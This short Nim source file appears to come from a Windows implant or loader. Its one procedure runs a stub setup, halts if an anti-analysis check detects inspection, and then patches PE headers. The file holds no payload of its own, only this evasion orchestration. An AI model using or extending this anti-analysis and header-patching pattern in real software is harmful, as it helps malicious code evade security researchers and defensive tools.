import ../../capabilities/patch
import ../winapi/stub
import evasion

proc main_preparations*(): void =
  # Runs the anti-analysis gate, then stub setup and the pe header patch
  stubMain()
  if not antiAnalysisGate():
    haltImmediately()
  patch_pe_headers()
